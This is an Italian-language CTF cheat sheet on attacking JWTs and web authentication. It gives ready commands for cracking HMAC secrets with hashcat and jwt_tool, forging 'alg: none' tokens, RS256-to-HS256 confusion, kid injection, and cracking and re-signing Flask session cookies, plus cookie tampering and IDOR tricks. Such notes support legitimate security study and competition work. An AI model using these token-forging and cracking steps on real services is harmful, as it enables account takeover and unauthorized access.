# WEB — JWT e bypass di autenticazione

Keyword per `./search.sh`: jwt, json web token, alg none, jwt secret, jwt_tool, hmac, kid, session, cookie, auth bypass, flask session, secret key.

Un token `xxxxx.yyyyy.zzzzz` (tre parti base64url) è un **JWT**: header.payload.firma. Si attacca la firma o la logica.

## Leggi/modifica
```bash
# decodifica header e payload (base64url)
echo 'HEADER' | base64 -d ; echo 'PAYLOAD' | base64 -d
```
Payload tipico: `{"user":"guest","admin":false}` → vuoi `admin:true` / `user:admin`.

## Attacchi classici
- **alg: none** — header `{"alg":"none"}`, firma vuota: alcuni server accettano token non firmati. Costruisci `base64url(header).base64url(payload).` (firma vuota).
- **Secret HMAC debole** (HS256) — bruteforza il segreto e rifirma:
```bash
python3 -m venv .venv && source .venv/bin/activate && pip install pyjwt
# crack con wordlist:
hashcat -m 16500 token.txt vendor/seclists/Passwords/Leaked-Databases/rockyou.txt
# oppure jwt_tool:
python3 jwt_tool.py <token> -C -d rockyou.txt
```
Trovato il segreto → rifirma il payload modificato con PyJWT (`jwt.encode(payload, secret, algorithm="HS256")`).
- **RS256 → HS256 confusion** — se il server usa la **chiave pubblica** RSA come segreto HMAC: firma HS256 usando il PEM pubblico come chiave.
- **kid injection** — `kid` path traversal (`../../dev/null` → segreto vuoto/noto) o SQLi nel `kid`.
- **jku/x5u** — header che punta a un JWKS: se non validato, servi la tua chiave.

## Flask session cookie
Cookie `session=eyJ...` firmato con `SECRET_KEY`:
```bash
pip install flask-unsign
flask-unsign --decode --cookie '<cookie>'
flask-unsign --unsign --cookie '<cookie>' --wordlist rockyou.txt      # crack secret
flask-unsign --sign --cookie "{'admin': True}" --secret '<trovato>'   # rifirma
```

## Altri bypass di auth
- Cookie banali (`admin=0`→`1`, `role=user`→`admin`, base64/esadecimale nel cookie).
- Logica: registrati come utente qualunque, poi cambia l'id/ruolo nelle richieste (IDOR).
- Password reset prevedibile / token OTP brute (vedi `prng-prediction.md` e la catena login).
